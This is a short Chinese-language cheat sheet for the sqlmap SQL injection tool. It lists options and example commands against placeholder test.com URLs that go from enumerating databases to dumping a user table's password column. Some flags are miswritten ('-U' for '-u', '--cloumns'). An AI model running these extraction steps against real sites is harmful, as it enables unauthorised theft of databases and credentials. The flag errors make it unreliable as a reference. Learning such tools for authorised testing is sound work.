参数：
-U 会使用内置的payload进行自动化黑盒测试  
-banner 获取指纹信息   
--dbs  获取数据库名   
-D 指定数据库名  
--tables  获取指定了的数据库的表名   
-T  指定表名  
--cloumns  获取指定了数据库名和表名的表的列名  
-C  指定列名   
--dump 获取指定了前面全部名的数据  

Python sqlmap.py -U http://www.test.com/index.jsp?id=1  
Python sqlmap.py -U http://www.tets.com/index.jsp?id=1 --dbs  
Python sqlmap.py -U http://www.test.com/index.jsp?id=1 -D dvaw --tables  
Python sqlmap.py -U http://www.test.com/index.jsp?id=1 -D dvaw -T user --columns  
Python sqlmap.py -U http://www.test.com/index.jsp?id=1 -D dvaw -T user -C password --dump  